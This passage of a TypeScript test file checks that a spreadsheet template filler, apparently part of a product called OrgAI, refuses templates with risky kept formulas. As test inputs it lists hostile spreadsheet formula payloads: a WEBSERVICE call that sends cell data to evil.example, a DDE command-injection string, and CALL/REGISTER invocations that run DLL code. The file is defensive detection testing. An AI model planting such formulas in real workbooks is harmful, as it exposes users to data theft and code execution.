      'xl/threadedComments/threadedComment1.xml': `${HEAD}<ThreadedComments xmlns="http://schemas.microsoft.com/office/spreadsheetml/2018/threadedcomments"><threadedComment ref="B2" id="{1}" personId="{2}"><text>SECRET_THREAD</text></threadedComment></ThreadedComments>`
    })
    expect((await refusal(threaded, FILL)).message).toMatch(/threaded comment in its data area/)
    const pivot = (source: string): string => `${HEAD}<pivotCacheDefinition xmlns="${NS_MAIN}"><cacheSource type="worksheet"><worksheetSource ref="A1:D3" ${source}/></cacheSource></pivotCacheDefinition>`
    const onData = await makeBook({ 'xl/pivotCache/pivotCacheDefinition1.xml': pivot('sheet="data"') })
    expect((await refusal(onData, FILL)).message).toMatch(/pivot table built on a sheet OrgAI is filling/)
    const onTable = await makeBook({ 'xl/pivotCache/pivotCacheDefinition1.xml': pivot('name="Table1"') })
    expect((await refusal(onTable, FILL)).message).toMatch(/pivot table built on a sheet OrgAI is filling/)
    // a pivot cache over a sheet that is not filled is not a copy of what is cleared
    const other = await makeBook({ 'xl/pivotCache/pivotCacheDefinition1.xml': pivot('sheet="Summary"') })
    expect((await xlsxFromTemplate(other, FILL)).buffer.length).toBeGreaterThan(0)
  })

  it('says that hidden sheets, other sheets and defined names keep their old content', async () => {
    const wb = WORKBOOK.replace('<sheet name="Scratch" sheetId="4" r:id="rId3"/>', '<sheet name="Scratch" sheetId="4" state="veryHidden" r:id="rId3"/>')
    const template = await makeBook({ 'xl/workbook.xml': wb })
    const r = await xlsxFromTemplate(template, FILL)
    expect(r.notes.join('\n')).toMatch(/Old content that stays: the other template sheets \(including the hidden ones "Scratch"\), the formulas and stored results on them, the defined names/)
    // and it is true: the other sheets are the template's own bytes
    const a = await partsOf(template)
    const b = await partsOf(r.buffer)
    for (const p of ['xl/worksheets/sheet2.xml', 'xl/worksheets/sheet3.xml']) expect(b.get(p)!.equals(a.get(p)!)).toBe(true)
  })
})

// ---------- security review M2: formulas that fetch data or run code ----------

describe('xlsxFromTemplate: kept formulas that fetch data or run code (M2)', () => {
  const summaryWith = (f: string): string => SHEET_SUMMARY.replace('<f>Data!D2</f>', `<f>${f}</f>`)

  it('refuses a template whose kept formulas call WEBSERVICE, FILTERXML, RTD, CALL, REGISTER, IMPORT* and the like', async () => {
    for (const f of [
      'WEBSERVICE("http://evil.example/"&amp;A2)',
      '_xlfn.WEBSERVICE(A2)',
      'webservice ("x")',
      'FILTERXML(A2,"//a")',
      'RTD("a","b","c")',
      'CALL("kernel32","WinExec","JC","calc",1)',
      'REGISTER("x.dll","f","J")',
      'REGISTER.ID("x.dll","f")',
      'IMPORTDATA("http://x")',
      'IMPORTTEXT(A2)',
      'CUBEVALUE("c")',
      'MAP(A1:A2,_xleta.WEBSERVICE)',
      "cmd|' /c calc'!A1",
      '_xll.Evil(1)',
      'IFERROR(1,WEBSERVICE("x"))'
    ]) {
      const e = await refusal(await makeBook({ 'xl/worksheets/sheet2.xml': summaryWith(f) }), FILL)
      expect(e.message, f).toMatch(/formula that uses .*, which can fetch data from outside the workbook or run code/)
      expect(e.data).toEqual(['Summary'])
    }
  })

  it('looks in defined names, data validations, conditional formats and table formulas too, on every sheet', async () => {
    const dn = WORKBOOK.replace('<definedName name="Rate">Data!$C$2</definedName>', '<definedName name="Rate">WEBSERVICE(&quot;http://x&quot;)</definedName>')
    expect((await refusal(await makeBook({ 'xl/workbook.xml': dn }), FILL)).message).toMatch(/WEBSERVICE/)
    const dv = SHEET_SUMMARY.replace('<pageMargins', '<dataValidations count="1"><dataValidation type="custom" sqref="A2"><formula1>CALL("a","b")</formula1></dataValidation></dataValidations><pageMargins')
    expect((await refusal(await makeBook({ 'xl/worksheets/sheet2.xml': dv }), FILL)).message).toMatch(/CALL/)
    const cf = SHEET_SCRATCH.replace('<pageMargins', '<conditionalFormatting sqref="A1"><cfRule type="expression" priority="1"><formula>FILTERXML(A1,"//x")</formula></cfRule></conditionalFormatting><pageMargins')
    expect((await refusal(await makeBook({ 'xl/worksheets/sheet3.xml': cf }), FILL)).message).toMatch(/FILTERXML/)
    const tbl = TABLE.replace('Table1[[#This Row],[Qty]]*', 'IMPORTDATA("x")*')
    expect((await refusal(await makeBook({ 'xl/tables/table1.xml': tbl }), { sheets: [{ name: 'Data', rows: [['a']] }] })).message).toMatch(/IMPORTDATA/)
  })

  it('does not count a formula the fill clears, text inside a string or a quoted name, or a bare name', async () => {
    // D2 of the filled sheet holds the call, and is cleared by the fill: nothing kept calls it
    const cleared = SHEET_DATA.replace('<f>B2*C2</f>', '<f>WEBSERVICE("x")</f>')
    const r = await xlsxFromTemplate(await makeBook({ 'xl/worksheets/sheet1.xml': cleared }), FILL)
    expect(await textOf(r.buffer, SHEET_XML)).not.toContain('WEBSERVICE')
    for (const f of ['SUM(A1:A2)', '"WEBSERVICE("&amp;A2', "'Call Log'!A1+1", 'Call+1', 'Register!A1', 'IFERROR(VLOOKUP(A1,B:C,2,0),"CALL(")', 'A2&amp;"|"']) {
      expect((await xlsxFromTemplate(await makeBook({ 'xl/worksheets/sheet2.xml': summaryWith(f) }), FILL)).buffer.length, f).toBeGreaterThan(0)
    }
  })

  it('riskyFormulaCall names the function', () => {
    expect(riskyFormulaCall('1+WEBSERVICE("a")')).toBe('WEBSERVICE')
    expect(riskyFormulaCall('_xlfn._xlws.FILTERXML(A1,"x")')).toBe('FILTERXML')
    expect(riskyFormulaCall('REGISTER.ID("a")')).toBe('REGISTER.ID')
    expect(riskyFormulaCall('SUM(A1:B2)*2')).toBeNull()
    expect(riskyFormulaCall('"RTD(" & A1')).toBeNull()
  })
})
